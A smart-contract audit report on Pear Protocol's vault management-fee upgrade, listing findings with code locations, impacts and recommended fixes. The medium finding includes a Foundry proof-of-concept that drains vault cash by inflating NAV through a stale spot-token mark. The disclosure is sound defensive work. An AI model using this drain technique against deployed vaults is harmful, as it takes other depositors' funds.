# 1. About Shieldify

Positioned as the first hybrid Web3 Security company, Shieldify shakes things up with a unique subscription-based auditing model that entitles the customer to unlimited audits within its duration, as well as top-notch service quality thanks to a disruptive 6-layered security approach. The company works with very well-established researchers in the space and has secured multiple millions in TVL across protocols, also can audit codebases written in Solidity, Vyper, Rust, Cairo, Move and Go.

Learn more about us at [shieldify.org](https://shieldify.org/).

# 2. Disclaimer

This security review does not guarantee bulletproof protection against a hack or exploit. Smart contracts are a novel technological feat with many known and unknown risks. The protocol, which this report is intended for, indemnifies Shieldify Security against any responsibility for any misbehavior, bugs, or exploits affecting the audited code during any part of the project's life cycle. It is also pivotal to acknowledge that modifications made to the audited code, including fixes for the issues described in this report, may introduce new problems and necessitate additional auditing.

# 3. About Pear Protocol - Vault Management Fee

Pear Vaults are managed pools of capital on HyperEVM, where depositors pool funds and a vault leader runs long/short strategies on Hyperliquid. Each vault is an ERC-4626 contract: depositors receive non-transferable shares that represent a pro-rata claim on the vault's net asset value (NAV), and deposits, withdrawals, NAV tracking and fee enforcement all run on HyperEVM.

Trading capital is bridged to HyperCore, where each vault has its own agent wallet that can place trades but cannot move funds anywhere except back to the vault. A cash buffer is kept in the vault contract on HyperEVM so that withdrawals can be paid instantly; exits that the buffer cannot cover are queued until funds are bridged back.

This review covers the management fee upgrade of the vault contracts. At a high level, the main functionalities are:

- A management fee on the vault's NAV of up to 2% a year accrues every second and is recorded as assets the vault owes the leader and Pear's fee recipient; `totalAssets()` deducts it and `claimManagementFee()` pays it out
- The leader sets the rate: cuts apply at once, raises take effect after a 30-day notice, and the Comptroller owner can enable the fee on existing vaults or force a vault's rate to zero
- Withdrawal fee raises wait for the same 30-day notice, and a queued withdrawal keeps the fee terms in force when it was filed
- Queued withdrawals settle in order from the head of the queue, and deposits are held for 300 blocks before they can exit or file a withdrawal request
- Listed HyperCore spot tokens held by the agent are counted in NAV at their USDC spot price
- A factory can create a vault, set its fee rates and fund it in a single transaction with the leader's signed consent, and each bootstrap mints non-redeemable seed shares

# 4. Risk Classification

|        Severity        | Impact: High | Impact: Medium | Impact: Low |
| :--------------------: | :----------: | :------------: | :---------: |
|  **Likelihood: High**  |   Critical   |      High      |   Medium    |
| **Likelihood: Medium** |     High     |     Medium     |     Low     |
|  **Likelihood: Low**   |    Medium    |      Low       |     Low     |

## 4.1 Impact

- **High** - results in a significant risk for the protocol’s overall well-being. Affects all or most users
- **Medium** - results in a non-critical risk for the protocol affects all or only a subset of users, but is still
  unacceptable
- **Low** - losses will be limited but bearable, and covers vectors similar to griefing attacks that can be easily repaired

## 4.2 Likelihood

- **High** - almost certain to happen and highly lucrative for execution by malicious actors
- **Medium** - still relatively likely, although only conditionally possible
- **Low** - requires a unique set of circumstances and poses non-lucrative cost-of-execution to rewards ratio for the actor

# 5. Security Review Summary

The security review lasted 6 days with a total of 96 hours dedicated to the audit by the Shieldify team.

Overall, the code is well-written. The audit report contributed by identifying one Medium, five Low and six Informational severity issues. They're mainly related to the valuation of listed spot tokens in NAV, management fee accrual and claims while exits are blocked, the new deposit guards, the gas cost of NAV reads and documentation that no longer matches the code.

The Pear team has done a great job with their test suite and provided support and responses to all of the questions that the Shieldify researchers had.

## 5.1 Protocol Summary

| **Project Name**             | Pear-Vault-ManagementFee-Upgrade                                                                                                                     |
| ---------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------- |
| **Repository**               | [pear-vault-smartcontracts](https://github.com/pear-protocol/pear-vault-smartcontracts)                                                              |
| **Type of Project**          | ERC-4626 Delegated Trading Vaults                                                                                                                    |
| **Security Review Timeline** | 6 days                                                                                                                                               |
| **Review Commit Hash**       | [8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc](https://github.com/pear-protocol/pear-vault-smartcontracts/tree/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc) |
| **Fixes Review Commit Hash** | [e27cd7a011fefa7496f39bc975fa9eb1c2161fe6](https://github.com/pear-protocol/pear-vault-smartcontracts/tree/e27cd7a011fefa7496f39bc975fa9eb1c2161fe6) |

## 5.2 Scope

The following smart contracts were in the scope of the security review:

| File                                      | nSLOC |
| ----------------------------------------- | :---: |
| src/Comptroller.sol                       |  526  |
| src/CoreWriterReadCaller.sol              |  95   |
| src/PearVault.sol                         |  783  |
| src/PearVaultFactory.sol                  |  199  |
| src/hyperliquid/ICoreWriter.sol           |   3   |
| src/hyperliquid/L1Read.sol                |  264  |
| src/libraries/HyperliquidHelper.sol       |  138  |
| src/libraries/ManagementFeeAccounting.sol |  41   |
| Total                                     | 2049  |

# 6. Findings Summary

The following number of issues have been identified, sorted by their severity:

- **Medium** issues: 1
- **Low** issues: 5
- **Info** issues: 6

| **ID** | **Title**                                                                                                                                                         | **Severity** |  **Status**  |
| :----: | ----------------------------------------------------------------------------------------------------------------------------------------------------------------- | :----------: | :----------: |
| [M-01] | Listed Spot Tokens Are Valued at a Mark That Stays Non-Zero on a Dead or One-Sided Book, so a Depositor Can Inflate NAV and Redeem Other Holders' Cash            |    Medium    | Acknowledged |
| [L-01] | NAV-Read Outages Freeze Exits, but Fees Keep Accruing Until `pearAdmin` Forces the Rate to Zero                                                                   |     Low      | Acknowledged |
| [L-02] | The New Zero-NAV Deposit Guard Can Refuse Every Deposit on a Pre-Upgrade Vault Whose Holders All Exited                                                           |     Low      | Acknowledged |
| [L-03] | `maxDeposit` and `maxMint` Ignore the New Third-Party Deposit Refusal and Quote Room for Deposits That Revert                                                     |     Low      |    Fixed     |
| [L-04] | NAV Reads Grow With Every New Perp Dex, so `deposit` Stops Fitting a 3M-Gas Small Block at 32 to 47 Dexes                                                         |     Low      | Acknowledged |
| [L-05] | `claimManagementFee` Pays Out While the Vault Is Paused and While an Inbound HyperCore Transfer Is Settling, Ahead of Queued Withdrawals                          |     Low      |    Fixed     |
| [I-01] | The Investor Guides Omit the Management Fee and Misstate When Withdrawals Can Be Filed and Settled                                                                |     Info     |    Fixed     |
| [I-02] | The Upgrade Runbook, Cast-Runner and Fee Plan Give Steps That Cost a Holder Their Queue Place, Revert, or Leave a Fee Claim Unpaid                                |     Info     |    Fixed     |
| [I-03] | `contract-reference.md` and NatSpec Misstate What `totalAssets` and `totalWithdrawn` Count, Who Can Settle, What a Quote Matches and What the Deposit Hold Blocks |     Info     |    Fixed     |
| [I-04] | `managementFeeClaim` Scales Pear's Share Down by a Leader Share It Will Not Pay                                                                                   |     Info     |    Fixed     |
| [I-05] | `CreateVault.s.sol` Sends the Bootstrap Fee in HYPE to an Address With No Code                                                                                    |     Info     |    Fixed     |
| [I-06] | `loadFirstDeposit`'s Floor Check Ignores `SEED_SHARES`, so a Bootstrap at the Documented Floor Panics When `minimumDeposit` Is Below `1e6`                        |     Info     |    Fixed     |

# 7. Findings

# [M-01] Listed Spot Tokens Are Valued at a Mark That Stays Non-Zero on a Dead or One-Sided Book, so a Depositor Can Inflate NAV and Redeem Other Holders' Cash

## Severity

Medium Risk

## Description

PR 37 added the listed spot leg to NAV (commit `05b2903`). `_listedSpotValue()` values each listed token the agent holds at one lot or more, other than the vault's asset token (`src/Comptroller.sol:188-190`), at `HyperliquidHelper.spotPx(t.spotIndex)`, read from precompile `0x0808`, and its only check on the price is `px == 0`. `known-issues.md:142` says "A failed, short or zero read reverts NAV (fail closed)". `known-issues.md:151-153` expects "a delisted market or a price read that stops resolving" to halt deposits, exits and queued settlement; it does not cover a book that empties while its mark still resolves. The leg was first declined because "a wrong or stale entry misprices every share in the vault" (`known-issues.md:171-174`); the residuals PR 37 accepts cover a price read that fails (`:151-157`) and a live price that moves (`:163-164`), not a mark that keeps resolving, unchanged, on an empty book while a newly received balance raises what holders can redeem. The runbook's recovery branch is keyed on `SpotPxFailed` (`upgrade-runbook.md:120`).

`0x0808` returns HyperCore's spot mark. Read-only mainnet reads found it non-zero on empty and one-sided books quoted in USDC, the only quote `listSpotToken()` accepts (`src/Comptroller.sol:722`):

- **Empty book:** the mark stays non-zero. USPYX/USDC `@189` had `bbo` (0, 0) (`0x080e`, asset 10189), no book levels and no recent trades, yet `0x0808` returned 620,000,000, which is 620.0 at 6 decimals (read 2026-12-07, HyperEVM block 53,273,152). It was one of 13 USDC books with no bid, no ask and a non-zero mark that day, as on 2026-12-05.
- **One-sided book:** the mark stays non-zero. The bid-only FXMR/USDC `@708` read 32.6485, the mean of its bid (5.001) and its last trade (60.296) (L1 block 1,246,161,095); it was still bid-only at the same mark on 2026-12-07.
- **Every market:** all 344 USDC-quoted markets read a non-zero mark (L1 block 1,246,161,095).

So the `px == 0` check does not fire on a dead or one-sided book, and the price read in `listSpotToken()` would have rejected none of those 344 markets. When a listed token's market dies or loses one side, NAV keeps valuing every held unit at the stale mark (empty book) or at a mark the last trade feeds into (one-sided book, as on `@708`). No setting stops it: the list is append-only (`src/Comptroller.sol:92-93`), and `setSpotTokenBuyEnabled(false)` keeps holdings valued (`upgrade-runbook.md:118`). Only pearAdmin pausing every vault on the Comptroller, one by one (`src/PearVault.sol:409`), or a Comptroller upgrade that drops or reprices the entry (`upgrade-runbook.md:120`), stops it; pausing only the vaults that hold the token is not enough, because anyone can send one lot to any vault's agent (`known-issues.md:153-154`).

Any depositor can exploit it; no role is needed. Path 1 is the finding; path 2 is shown because it defeats a fix that reverts only on a zero bid:

1. **Dead book: donation.** Token T is listed while its USDC book is deep. Later the book empties and the mark stays at P_stale. The attacker deposits D, waits the 300 `DEPOSIT_HOLD_BLOCKS` (`src/PearVault.sol:238`), acquires Q of T elsewhere (the empty USDC book sells none) and sends it to the vault's agent on HyperCore, which any account can do (`known-issues.md:153`: "anyone can send one lot"). With N the NAV before the deposit, NAV rises by Q × P_stale, and the attacker's shares redeem about D / (N + D) of that rise, less exit fees, out of the other holders' cash; they gain when that exceeds what Q of T cost them.
2. **Bid-only book: self-cross.** The ask side empties while the agent holds T. The attacker deposits, waits out the hold, then posts a minimum-size ask at a price P above the bid from one account and lifts it from another. The ask side is empty again and the last trade is P; if the mark follows the `@708` reading, it becomes (bid + P) / 2, and the attacker redeems at that mark, provided no new ask or trade comes first. This is close to the thin-book risk `known-issues.md:163-164` accepts, but the bid stays non-zero throughout.

## Location of Affected Code

File: [src/libraries/HyperliquidHelper.sol#L267-L276](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/libraries/HyperliquidHelper.sol#L267-L276)

```solidity
/**
 * @notice Price of a spot market's base token in USDC, at `8 - szDecimals` decimals.
 * @dev Fails closed: a failed or short read, or a zero price, reverts the NAV read.
 */
function spotPx(uint32 spotIndex) internal view returns (uint256 px) {
    (bool success, bytes memory result) = SPOT_PX_PRECOMPILE_ADDRESS
        .staticcall{ gas: SPOT_PROBE_GAS }(abi.encode(spotIndex));
    if (success && result.length >= 32) px = abi.decode(result, (uint64));
    if (px == 0) revert SpotPxFailed(spotIndex);
}
```

File: [src/Comptroller.sol#L184-L194](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/Comptroller.sol#L184-L194)

```solidity
function _listedSpotValue(address agent, uint64 assetTokenId) private view returns (uint256 value) {
    uint256 count = _listedSpotTokens.length;
    for (uint256 i = 0; i < count; i++) {
        ListedSpotToken memory t = _listedSpotTokens[i];
        if (t.tokenId == assetTokenId) continue;
        uint256 balance = HyperliquidHelper.getListedSpotBalance(agent, t.tokenId);
        if (balance < 10 ** (uint256(t.weiDecimals) - t.szDecimals)) continue;
        uint256 px = HyperliquidHelper.spotPx(t.spotIndex);
        value += balance * px * 1e6 / 10 ** (uint256(t.weiDecimals) + 8 - t.szDecimals);
    }
}
```

File: [src/Comptroller.sol#L721-L727](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/Comptroller.sol#L721-L727)

```solidity
(uint64 base, uint64 quote) = HyperliquidHelper.spotMarketTokens(spotIndex);
require(tokenId != 0 && base == tokenId && quote == 0, "Not the token's USDC market");
(uint8 szDecimals, uint8 weiDecimals) = HyperliquidHelper.tokenDecimals(tokenId);
require(szDecimals <= 8 && szDecimals <= weiDecimals, "Bad size decimals");
HyperliquidHelper.spotPx(spotIndex);

_listedSpotTokens.push(ListedSpotToken(tokenId, spotIndex, weiDecimals, szDecimals, false));
```

File: [src/Comptroller.sol#L92-L94](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/Comptroller.sol#L92-L94)

```solidity
/// @notice Spot tokens every vault's NAV values at their USDC `spotPx`. Append-only: a
///         vault may hold any entry, so none is ever removed or remapped.
ListedSpotToken[] private _listedSpotTokens;
```

File: [known-issues.md#L151-L153](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/known-issues.md#L151-L153)

```markdown
- **A broken price read freezes the vaults that hold the token.** Entries are never removed,
  so a delisted market or a price read that stops resolving halts deposits, exits and queued
  settlement for every vault holding at least one lot of it, and anyone can send one lot
```

File: [upgrade-runbook.md#L120](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/upgrade-runbook.md#L120)

```markdown
**When a listed token's price read breaks.** NAV reverts with `SpotPxFailed(spotIndex)` for every vault whose agent holds the token, which halts deposits, exits and queued settlement. Selling the token through the backend clears it for that vault, because the unsold remainder below one lot is not valued. A sender who keeps sending a lot or more undoes that. If the market is gone for good, the only fix is a Comptroller upgrade that drops or reprices the entry.
```

## Impact

An untrusted depositor takes other holders' cash.

- **Dead book.** A vault holds a 100,000 USDHL leader seed and a 400,000 USDHL victim deposit. The attacker deposits 500,000 and sends the agent 14,257 T marked at 63.129, a token with no bid. NAV goes from 999,999 to 1,900,029.153 USDHL. The attacker redeems 940,609.43 USDHL, 440,609.43 more than they deposited, before what the 14,257 T cost them. The leader and the victim are left with 49,984.47 USDHL of cash, while the victim's shares still preview 752,487.55.
- **Bid-only book.** A 100,000 seed and a 100,000 victim sit in a vault whose agent holds 1,000 HYPE, and the best bid is 55. The attacker deposits 260,000. The test moves the mark from 57.518 to 327.5, where the `@708` reading puts it after a 0.02 HYPE self-cross at 600, and NAV goes from 517,517 to 787,499 USDHL. The attacker redeems 391,721.46, a net +131,720.46 after an assumed 1 USDHL cross cost. The prior holders keep 64,361.33 USDHL of cash and the 1,000 HYPE.

The test keeps every deposit as vault cash (`setMinCashFlowBPS(0)`, `test/VaultFixture.sol:111`). With the default of 1000, deposits keep about 10% of NAV on HyperEVM (`src/PearVault.sol:522`), so an instant redemption must fit that cash; the attacker can queue the rest, which is priced at settlement (`src/PearVault.sol:1474`) and paid at the stale mark only if the mark still resolves then and vault cash plus what the agent can transfer covers it (`:1477-1482`). Likelihood is Low. It needs a listed, deep market (the runbook's listing example is HYPE `@107`, `upgrade-runbook.md:113`) to die or lose one side. On 2026-12-05 (L1 block 1,246,161,095), 9 of the 344 USDC books were one-sided and 13 were empty. Once it happens, any depositor can use it after the 300-block deposit hold, until the vaults are paused or the Comptroller is upgraded. The gain is the inflated redemption less what the donated tokens cost, and an instant exit must fit the cash left after the queue reserve (`src/PearVault.sol:1316-1320`).

## Proof of Concept

The dead-book test mocks `0x0808` with an illustrative stale mark of 63.129 (any non-zero mark behaves the same); the bid-only test uses illustrative HYPE marks. `test_M01_deadBook_donationDrain()` is the main path; it credits the donated T at no cost. `test_M01_bidOnlyBook_selfCrossDrain()` is the bid-only variant; its `0x080e` mock returns a non-zero bid, as on `@708`, which no NAV or vault code reads. `test_M01_bidOnlyBook_minBidValuationClosesIt()` models the first recommendation by mocking `0x0808` to the bid; it changes no contract code.

Add as `test/M01SpotMark.t.sol`:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import { VaultFixture, PearVault } from "test/VaultFixture.sol";
import { SpotMocks } from "test/SpotMocks.sol";

// The mocks reproduce what 0x0808 (spot mark) and 0x080e (bbo) return on mainnet:
// - an empty book keeps a non-zero mark: USPYX/USDC @189 reads 620.0 with bbo (0, 0);
// - the bid-only FXMR @708 reads the mean of its bid and last trade:
//   32.6485 = (bid 5.001 + last 60.296) / 2.
contract M01SpotMarkTest is VaultFixture {
    address internal constant BBO = 0x000000000000000000000000000000000000080e;

    // ------------------------------------------------------------ dead book
    uint64 constant DEAD = 500; // a listed token whose USDC book later empties
    uint32 constant DEAD_SPOT = 600;
    uint64 constant STALE_PX = 63_129_000; // 63.129, an illustrative stale mark

    /// The book dies, the mark stays at 63.129, and nothing reverts. Anyone donates tokens
    /// nobody will buy to the agent and redeems their share of the phantom NAV.
    function test_M01_deadBook_donationDrain() public {
        PearVault v = _newVault(0, 0); // leader seed: 100,000 USDC
        address agent = v.agent();
        _deposit(v, user2, 400_000e6); // victim

        // Listed while its book was deep; later the book empties and the mark stays.
        SpotMocks.mockMarket(DEAD_SPOT, DEAD, 0, 2, 8);
        SpotMocks.mockPx(DEAD_SPOT, STALE_PX);
        vm.prank(owner);
        comptroller.listSpotToken(DEAD, DEAD_SPOT);
        SpotMocks.mockBalance(agent, DEAD, 0);
        vm.mockCall(BBO, abi.encode(uint32(10_000 + DEAD_SPOT)), abi.encode(uint64(0), uint64(0)));

        // The attacker deposits and waits out the 300-block hold.
        uint256 aShares = _deposit(v, user1, 500_000e6);
        uint256 navBefore = v.totalAssets();

        // The attacker sends 14,257 DEAD to the agent on HyperCore (no bid: worth ~0).
        SpotMocks.mockBalance(agent, DEAD, 14_257e8);
        uint256 navAfter = v.totalAssets();
        assertEq(navAfter - navBefore, 900_030_153_000, "14,257 x 63.129 added to NAV");

        uint256 bal0 = token.balanceOf(user1);
        vm.prank(user1);
        v.redeem(aShares, user1, user1);
        uint256 got = token.balanceOf(user1) - bal0;
        uint256 cashLeft = token.balanceOf(address(v));

        emit log_named_decimal_uint("NAV before donation", navBefore, 6);
        emit log_named_decimal_uint("NAV after donation", navAfter, 6);
        emit log_named_decimal_uint("attacker received", got, 6);
        emit log_named_decimal_uint("vault USDC cash left", cashLeft, 6);
        emit log_named_decimal_uint("victim claim after", v.previewRedeem(v.balanceOf(user2)), 6);

        assertGt(got, 940_000e6, "attacker turns 500k into > 940k");
        assertLt(cashLeft, 50_100e6, "leader and victim keep < 50.1k of cash behind 500k");
    }

    // ------------------------------------------------------------ bid-only book
    uint64 constant LIVE = 60_036_000; // HYPE/USDC @107 mark, 60.036
    uint64 constant BID = 55_000_000; // the ask side empties; the best bid is 55
    uint64 constant P_CROSS = 600_000_000; // the attacker's self-cross price, 600
    uint256 constant CROSS_COST = 1e6; // fees on one ~12 USDC cross, rounded up

    function _bidOnlyRun(bool minBidValuation) internal returns (int256 net, uint256 cashLeft) {
        PearVault v = _newVault(0, 0); // leader seed: 100,000 USDC
        _deposit(v, user2, 100_000e6); // victim
        SpotMocks.mockHype();
        SpotMocks.mockPx(SpotMocks.HYPE_SPOT, LIVE);
        vm.prank(owner);
        comptroller.listSpotToken(SpotMocks.HYPE, SpotMocks.HYPE_SPOT);
        SpotMocks.mockBalance(v.agent(), SpotMocks.HYPE, 1_000e8); // the agent holds 1,000 HYPE

        // The ask side empties: bbo (55, 0), mark = (55 + 60.036) / 2 = 57.518.
        vm.mockCall(BBO, abi.encode(uint32(10_000 + SpotMocks.HYPE_SPOT)), abi.encode(BID, uint64(0)));
        SpotMocks.mockPx(SpotMocks.HYPE_SPOT, minBidValuation ? BID : (BID + LIVE) / 2);

        uint256 aShares = _deposit(v, user1, 260_000e6);
        uint256 navBefore = v.totalAssets();

        // One account posts a 0.02 HYPE ask at 600 and another lifts it. The ask side is
        // empty again and the last trade is 600: mark = (55 + 600) / 2 = 327.5.
        SpotMocks.mockPx(SpotMocks.HYPE_SPOT, minBidValuation ? BID : (BID + P_CROSS) / 2);
        (, bytes memory r) = BBO.staticcall(abi.encode(uint32(10_000 + SpotMocks.HYPE_SPOT)));
        (uint64 bid,) = abi.decode(r, (uint64, uint64));
        assertGt(bid, 0, "a revert-on-zero-bid check does not fire");
        uint256 navAfter = v.totalAssets();

        uint256 bal0 = token.balanceOf(user1);
        vm.prank(user1);
        v.redeem(aShares, user1, user1);
        uint256 got = token.balanceOf(user1) - bal0;
        net = int256(got) - int256(260_000e6) - int256(CROSS_COST);
        cashLeft = token.balanceOf(address(v));

        emit log_named_decimal_uint("NAV before cross", navBefore, 6);
        emit log_named_decimal_uint("NAV after cross", navAfter, 6);
        emit log_named_decimal_uint("attacker received", got, 6);
        emit log_named_decimal_int("attacker net", net, 6);
        emit log_named_decimal_uint("vault USDC cash left", cashLeft, 6);
    }

    /// At 8c95a82, and with a revert-on-zero-bid fix: one self-cross lifts the mark
    /// from 57.518 to 327.5 and the attacker redeems at it.
    function test_M01_bidOnlyBook_selfCrossDrain() public {
        (int256 net, uint256 cashLeft) = _bidOnlyRun(false);
        assertGt(net, 120_000e6, "attacker nets > 120k from one ~12 USDC cross");
        assertLt(cashLeft, 70_000e6, "prior holders keep < 70k of cash and 1,000 HYPE");
    }

    /// Valued at min(spotPx, bestBid) = 55, the same play loses the exit fee.
    function test_M01_bidOnlyBook_minBidValuationClosesIt() public {
        (int256 net,) = _bidOnlyRun(true);
        assertLt(net, 0, "no gain at the best bid");
    }
}
```

Run from the repo root: `forge test --match-test test_M01_ -vv`

```
[PASS] test_M01_bidOnlyBook_minBidValuationClosesIt() (gas: 1894376)
Logs:
  NAV before cross: 514999.000000
  NAV after cross: 514999.000000
  attacker received: 257425.742574
  attacker net: -2575.257426
  vault USDC cash left: 200000.000001

[PASS] test_M01_bidOnlyBook_selfCrossDrain() (gas: 1894615)
Logs:
  NAV before cross: 517517.000000
  NAV after cross: 787499.000000
  attacker received: 391721.460070
  attacker net: 131720.460070
  vault USDC cash left: 64361.325330

[PASS] test_M01_deadBook_donationDrain() (gas: 1921494)
Logs:
  NAV before donation: 999999.000000
  NAV after donation: 1900029.153000
  attacker received: 940609.432194
  vault USDC cash left: 49984.473485
  victim claim after: 752487.545755

Suite result: ok. 3 passed; 0 failed; 0 skipped; finished in 9.68ms (8.23ms CPU time)
```

## Recommendation

1. **Value each listed unit at `min(spotPx, bestBid)`.** Read `bbo` from `0x080e` (asset `10000 + spotIndex`, capped at `SPOT_PROBE_GAS`); the repo already binds it in `src/hyperliquid/L1Read.sol:288`. The bid and `spotPx()` share a scale: on `@107`, `bbo` read bid 59,728,000 against `spotPx()` 59,682,000 on 2026-12-05 (around HyperEVM block 53,059,201). Revert `SpotPxFailed` when the read fails or the bid is 0. At listing, require `bid > 0 && ask > 0`. Reverting on a zero bid alone is not enough: the bid-only `@708` book keeps a non-zero bid, and its mark follows the last trade, which the bid-only test assumes a self-cross sets. In the PoC, the same bid-only play valued at the bid nets −2,575.26 USDHL: the exit fee and the assumed 1-unit cross cost. Each held token then adds one capped read, which `maxBatchWithdrawalRequests()` must budget.
2. **Add a lever.** Give the owner a way to switch an entry to fail-closed while it keeps its slot, or at least add a runbook rule to watch every listed book and pause all vaults when one empties or loses a side.
3. **Fix the docs.** Add to `known-issues.md:151-153` and `upgrade-runbook.md:120` that an empty or one-sided book does not revert: its mark stays non-zero and NAV keeps valuing the token.

## Team Response

Acknowledged, partially fixed.

# [L-01] NAV-Read Outages Freeze Exits, but Fees Keep Accruing Until `pearAdmin` Forces the Rate to Zero

## Severity

Low Risk

## Description

PR 37 added the management fee, and it stops accruing when `status() != Active` (`src/Comptroller.sol:397-398`), because "new exits are blocked then" (`management-fee-plan.md:19`). A failed HyperCore read in NAV (`SpotBalanceFailed` on the asset token, on USDC when it is not the asset, or on a listed token, `SpotPxFailed` on a listed token held at one lot or more or `AccountMarginSummaryFailed` on an in-count dex) blocks every exit while the vault stays Active.

`redeem()`, `withdraw()` and settlement book the fee before they pay (`src/PearVault.sol:964`, `:985`, `:1719`, `:1746`), and `requestWithdrawal()` prices the request through `super.previewRedeem()` (`src/PearVault.sol:923`). `lastAccrual` keeps its pre-outage time, so the first booking after recovery bills the whole outage at the recovered NAV (`src/Comptroller.sol:401-408`).

`enableManagementFee()`, `setManagementFeeRate()` and `forceManagementFeeToZero()` each call `accrueManagementFee()` unguarded before they act (`src/Comptroller.sol:259`, `:286`, `:302`), so all three revert during the outage, although `management-fee-plan.md:152` says "The Comptroller owner can force a vault's rate to 0 at any time". A pause unblocks them only at its own timestamp (`src/PearVault.sol:412-413`, `:1239`), after that, `_accrueManagementFee()` reads NAV (`src/PearVault.sol:1240`) before the Comptroller returns 0 for a non-Active vault.

## Location of Affected Code

File: [src/Comptroller.sol#L397-L398](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/Comptroller.sol#L397-L398)

```solidity
// No fee builds up while the vault is Paused or Inactive: new exits are blocked then.
if (IManagementFeeVault(vault).status() != 0) return (0, uint64(remainder));
```

File: [src/Comptroller.sol#L301-L302](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/Comptroller.sol#L301-L302)

```solidity
function forceManagementFeeToZero(address vault) external onlyOwner {
    IManagementFeeVault(vault).accrueManagementFee();
```

`enableManagementFee()` (L259) and `setManagementFeeRate()` (L286) make the same call.

File: [src/PearVault.sol#L1238-L1241](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L1238-L1241)

```solidity
function _accrueManagementFee() private {
    if (_managementFee.lastAccrual == block.timestamp) return;
    totalWithdrawn += ManagementFeeAccounting.accrue(_managementFee, comptroller(), _managementFeeBase());
}
```

File: [management-fee-plan.md#L152](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/management-fee-plan.md#L152)

```markdown
The Comptroller owner can force a vault's rate to 0 at any time, for example, if a manager is charging fees but not trading. This applies at once, like any cut, and cancels any scheduled raise. Fees earned before the change stay owed.
```

## Impact

Unless pearAdmin pauses the vault, which drops the leader's and Pear's unbooked fee (`src/PearVault.sol:412-413`), holders who cannot exit are billed for the outage, and the Comptroller owner cannot force the rate to 0 meanwhile, except in a block where `lastAccrual` already equals the block timestamp, which pearAdmin can create by calling `setVaultStatus()`, even with the current status; during the outage that call books nothing and drops the unbooked fee, as a pause does (`src/PearVault.sol:409-416`, `:1238-1240`).

It is Low because the charge is capped at 2% a year of NAV (`src/Comptroller.sol:98`) over the outage, a pause stops it, and the outage needs an external HyperCore read failure.

## Recommendation

1. In `forceManagementFeeToZero()`, wrap the booking in `try IManagementFeeVault(vault).accrueManagementFee() {} catch {}`. A failed booking then forgives the fee earned since the last booking, which favours holders but departs from the plan's rule that "Fees earned before the change stay owed" (`management-fee-plan.md:152`); to keep them, store the cut time and bill the old rate up to it at the next successful booking. Other rate changes stay strict.
2. In `_accrueManagementFee()`, when the vault is not Active, set `_managementFee.lastAccrual = uint64(block.timestamp)` and return without reading NAV. The fee for that interval is 0 by design, so a pause then lets the three functions run during an outage.
3. State at `management-fee-plan.md:19` that an Active vault whose NAV read fails keeps accruing, and at `:152` how forcing the rate to 0 works while NAV cannot be read.

## Team Response

Acknowledged, fixed only for a paused vault.

# [L-02] The New Zero-NAV Deposit Guard Can Refuse Every Deposit on a Pre-Upgrade Vault Whose Holders All Exited

## Severity

Low Risk

## Description

PR 37 added `if (nav == 0) revert InvalidAmount();` to `_guardDeposit()`, under the comment "Supply is never zero here" (`src/PearVault.sol:822-825`), and `if (nav == 0) return 0;` to `Comptroller.depositAllowance()` (`src/Comptroller.sol:205`). That holds only for vaults bootstrapped with seed shares; `upgrade-runbook.md:124` says vaults bootstrapped before the upgrade "have no seed shares, so their supply can still return to zero".

At zero supply, `_assetsBeforeManagementFee()` counts only the vault's free cash and ignores HyperCore (`src/PearVault.sol:681`), and a last full exit at a share price of 1.0 or less pays out the whole NAV, since `floor(S × (A + 1) / (S + 1)) = A` for `A <= S`. If that exit leaves no vault cash above reserves and fees owed, `totalAssets()` is then 0, so every `deposit()` and `mint()` that passes the earlier checks reverts `InvalidAmount`, `maxDeposit()` reads 0, and `loadFirstDeposit()` stays closed because `firstDepositLoaded` is set (`src/PearVault.sol:546`).

A share price of 1.0 or less is one way to get there; a last exit settled from the queue that pulls its shortfall from the agent (`src/PearVault.sol:1477-1482`) also leaves no free cash, at any share price. The comment at `src/PearVault.sol:768-772` records that an earlier guard was rejected because it refused deposits on a vault everyone had exited.

## Location of Affected Code

File: [src/PearVault.sol#L822-L825](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L822-L825)

```solidity
// NAV is floored at zero, for one when fees owed exceed gross value. A deposit then
// would mint shares worth nothing and fund those fees. Supply is never zero here.
uint256 nav = totalAssets();
if (nav == 0) revert InvalidAmount();
```

File: [src/PearVault.sol#L681](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L681)

```solidity
if (totalSupply() == 0) return vaultAssetBalance;
```

File: [src/Comptroller.sol#L205](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/Comptroller.sol#L205)

```solidity
if (nav == 0) return 0;
```

## Impact

A pre-upgrade vault left with no shares and no free cash refuses all deposits until someone donates to it and integrators see a `maxDeposit()` of 0.

